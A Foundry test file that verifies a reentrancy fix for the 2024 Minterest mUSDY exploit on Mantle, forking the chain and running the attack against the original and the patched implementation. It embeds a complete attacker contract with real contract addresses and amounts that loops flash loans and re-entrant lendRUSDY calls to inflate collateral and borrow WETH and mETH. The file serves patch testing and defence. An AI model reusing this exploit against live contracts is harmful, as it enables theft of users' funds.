// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Minterest mUSDY exploit (Mantle, July 2024).
//
// The fix (patch/fix.diff): MUSDYToken.lendRUSDY() gets the market's `nonReentrant`
// modifier, as in the implementation Minterest upgraded the mUSDY proxy to after the
// incident (0x14727171e92800acfe7c4ccfa4f9e572614ff033). lendRUSDY() can then no longer
// run inside the market's own flashLoan() callback, where the market's USDY cash is out
// on loan and its exchange rate reads far too low.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the mUSDY implementation behind the proxy.
//
// Run offline: _shared/run_poc.sh 2024-07-Minterest_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IERC3156FlashBorrowerLike {
    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32);
}

interface IMUSDY is IERC20Like {
    function maxFlashLoan(address token) external view returns (uint256);
    function flashFee(address token, uint256 amount) external view returns (uint256);
    function flashLoan(IERC3156FlashBorrowerLike receiver, address token, uint256 amount, bytes calldata data)
        external
        returns (bool);
    function redeemUnderlying(uint256 redeemAmount) external;
    function lendRUSDY(uint256 rUsdyLendAmount) external;
    function exchangeRateStored() external view returns (uint256);
    function accrueInterest() external;
}

interface IRUSDY is IERC20Like {
    function wrap(uint256 usdyAmount) external;
}

interface IMarket {
    function borrow(uint256 amount) external;
}

IMUSDY constant MUSDY = IMUSDY(0x5edBD8808F48Ffc9e6D4c0D6845e0A0B4711FD5c); // proxy
address constant MUSDY_IMPL = 0x4B351368459ccC0024197D24Ab7ba278E4c6f510; // MUSDYToken_Mantle
IRUSDY constant RUSDY = IRUSDY(0xab575258d37EaA5C8956EfABe71F4eE8F6397cF3);
IERC20Like constant USDY = IERC20Like(0x5bE26527e817998A7206475496fDE1E68957c5A6);
IERC20Like constant WETH = IERC20Like(0xdEAddEaDdeadDEadDEADDEAddEADDEAddead1111);
IERC20Like constant METH = IERC20Like(0xcDA86A272531e8640cD7F1a92c01839911B90bb0);
IMarket constant MWETH = IMarket(0xfa1444aC7917d6B96Cac8307E97ED9c862E387Be);
IMarket constant MMETH = IMarket(0x5aA322875a7c089c1dB8aE67b6fC5AbD11cf653d);
address constant FLASH_POOL = 0xe38E3a804eF845e36F277D86Fb2b24b8C32B3340;
address constant SUPERVISOR = 0xe53a90EFd263363993A3B41Aa29f7DaBde1a932D;

/// The DeFiHackLabs attack from test/Minterest_exp.sol, moved into its own contract so
/// it can run against both versions. Same calls, same amounts.
contract MinterestAttacker is IERC3156FlashBorrowerLike {
    bytes4 private constant TARGET_FUNCTION_SELECTOR = 0x847d282d;
    uint256 public wrapAmount;

    function run() external {
        USDY.approve(address(MUSDY), type(uint256).max);
        USDY.approve(address(RUSDY), type(uint256).max);
        RUSDY.approve(address(MUSDY), type(uint256).max);
        MUSDY.approve(address(MUSDY), type(uint256).max);
        address[] memory markets = new address[](1);
        markets[0] = address(MUSDY);
        SUPERVISOR.call(abi.encodeWithSignature("enableAsCollateral(address[])", markets));
        FLASH_POOL.call(
            abi.encodeWithSelector(bytes4(0x490e6cbc), address(this), 0, 4_265_391_252_891_663_973_703_824, "")
        );
        MWETH.borrow(223 ether);
        MMETH.borrow(204 ether);
    }

    function myFunction(uint256, uint256, uint256) public {
        uint256 i = 0;
        wrapAmount = 4_265_037_756_531_702_250_012_049;
        while (i < 24) {
            uint256 amount = MUSDY.maxFlashLoan(address(USDY));
            MUSDY.flashLoan(this, address(USDY), amount, "");
            MUSDY.redeemUnderlying(4_265_817_792_016_953_140_101_195);
            i++;
        }
        USDY.transfer(msg.sender, 4_265_817_792_016_953_140_101_195);
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        RUSDY.wrap(wrapAmount);
        wrapAmount -= 383_885_212_760_249_758;
        MUSDY.lendRUSDY(RUSDY.balanceOf(address(this)));
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    fallback() external payable {
        require(msg.data.length >= 4, "Invalid data");
        bytes4 selector;
        assembly {
            selector := calldataload(0)
        }
        if (selector == TARGET_FUNCTION_SELECTOR) {
            uint256 a;
            uint256 b;
            uint256 c;
            assembly {
                a := calldataload(4)
                b := calldataload(36)
                c := calldataload(68)
            }
            myFunction(a, b, c);
        } else {
            revert("Function not recognized");
        }
    }

    receive() external payable {}
}

/// An honest ERC-3156 borrower: takes the market's USDY, repays it plus the fee, never re-enters.
contract HonestFlashBorrower is IERC3156FlashBorrowerLike {
    function borrow(uint256 amount) external {
        USDY.approve(address(MUSDY), type(uint256).max);
        MUSDY.flashLoan(this, address(USDY), amount, "");
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external pure returns (bytes32) {
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

contract MinterestPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4b351368459ccc0024197d24ab7ba278e4c6f510.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8556", 66_416_576);
        vm.label(address(MUSDY), "mUSDY");
        vm.label(MUSDY_IMPL, "MUSDYToken_Mantle");
        vm.label(address(RUSDY), "rUSDY");
        vm.label(address(USDY), "USDY");
    }

    function _applyPatch() internal {
        vm.etch(MUSDY_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deploy() internal returns (MinterestAttacker attacker) {
        attacker = new MinterestAttacker{salt: bytes32(uint256(0x4d494e54))}();
    }

    /// Control: on the original code the attack mints ~874.4 billion mUSDY (87.44e18 raw, 8 decimals) of collateral and borrows 223 WETH + 204 mETH.
    function test_vulnerable_exploitDrainsWethAndMethMarkets() public {
        MinterestAttacker attacker = _deploy();
        uint256 mwethBefore = WETH.balanceOf(address(MWETH));
        uint256 mmethBefore = METH.balanceOf(address(MMETH));
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker mUSDY", MUSDY.balanceOf(address(attacker)), 8);
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker mETH", METH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(attacker)), 223 ether, "attacker borrowed 223 WETH");
        assertEq(METH.balanceOf(address(attacker)), 204 ether, "attacker borrowed 204 mETH");
        assertEq(WETH.balanceOf(address(MWETH)), mwethBefore - 223 ether, "mWETH market lost 223 WETH");
        assertEq(METH.balanceOf(address(MMETH)), mmethBefore - 204 ether, "mMETH market lost 204 mETH");
    }

    /// Same attack on the patched code: lendRUSDY reverts inside the flash loan, no mUSDY is minted,
    /// and the final borrow fails with E205 (insufficient liquidity). The markets keep their funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MinterestAttacker attacker = _deploy();
        uint256 mwethBefore = WETH.balanceOf(address(MWETH));
        uint256 mmethBefore = METH.balanceOf(address(MMETH));
        uint256 musdyCashBefore = USDY.balanceOf(address(MUSDY));

        // The reentrant lendRUSDY reverts inside the pool's flash(); the exploit's low-level call
        // swallows that, so the attack's last visible failure is the uncollateralised borrow.
        vm.expectRevert(bytes("E205"));
        attacker.run();

        emit log_named_decimal_uint("patched: mWETH WETH (unchanged)", WETH.balanceOf(address(MWETH)), 18);
        emit log_named_decimal_uint("patched: mMETH mETH (unchanged)", METH.balanceOf(address(MMETH)), 18);
        assertEq(WETH.balanceOf(address(MWETH)), mwethBefore, "mWETH keeps its WETH");
        assertEq(METH.balanceOf(address(MMETH)), mmethBefore, "mMETH keeps its mETH");
        assertEq(USDY.balanceOf(address(MUSDY)), musdyCashBefore, "mUSDY keeps its USDY");
        assertEq(WETH.balanceOf(address(attacker)), 0, "no WETH borrowed");
        assertEq(METH.balanceOf(address(attacker)), 0, "no mETH borrowed");
        assertEq(MUSDY.balanceOf(address(attacker)), 0, "no mUSDY minted");

    }

    /// The patch keeps the rUSDY entry point working for honest users: an ordinary lendRUSDY
    /// (outside any flash loan) mints mUSDY at the market rate, and redeemUnderlying returns the USDY.
    function test_patched_lendRUSDYAndRedeemStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 usdyIn = 10_000 ether;
        deal(address(USDY), alice, usdyIn);

        vm.startPrank(alice);
        USDY.approve(address(RUSDY), type(uint256).max);
        RUSDY.wrap(usdyIn);
        uint256 rUsdy = RUSDY.balanceOf(alice);
        RUSDY.approve(address(MUSDY), type(uint256).max);

        MUSDY.accrueInterest();
        uint256 rate = MUSDY.exchangeRateStored();
        MUSDY.lendRUSDY(rUsdy);
        uint256 minted = MUSDY.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice rUSDY lent", rUsdy, 18);
        emit log_named_decimal_uint("patched: alice mUSDY minted", minted, 8);
        assertEq(RUSDY.balanceOf(alice), 0, "all rUSDY taken");
        // rUSDY unwraps back to (almost exactly) the USDY wrapped; the mint is at the market rate.
        assertApproxEqRel(minted, (usdyIn * 1e18) / rate, 1e12, "minted at the market exchange rate");

        uint256 redeemAmount = usdyIn - 1 ether; // leave a little for rUSDY rounding
        MUSDY.redeemUnderlying(redeemAmount);
        vm.stopPrank();
        assertEq(USDY.balanceOf(alice), redeemAmount, "alice gets her USDY back");
        assertLt(MUSDY.balanceOf(alice), minted, "mUSDY burned on redeem");
    }

    /// Flash loans of the market's USDY still work for a borrower that repays without re-entering.
    function test_patched_flashLoanStillWorks() public {
        _applyPatch();
        HonestFlashBorrower borrower = new HonestFlashBorrower{salt: bytes32(uint256(1))}();
        uint256 amount = MUSDY.maxFlashLoan(address(USDY));
        uint256 fee = MUSDY.flashFee(address(USDY), amount);
        deal(address(USDY), address(borrower), fee);
        uint256 cashBefore = USDY.balanceOf(address(MUSDY));
        borrower.borrow(amount);
        assertEq(USDY.balanceOf(address(MUSDY)), cashBefore + fee, "loan repaid with fee");
    }
}
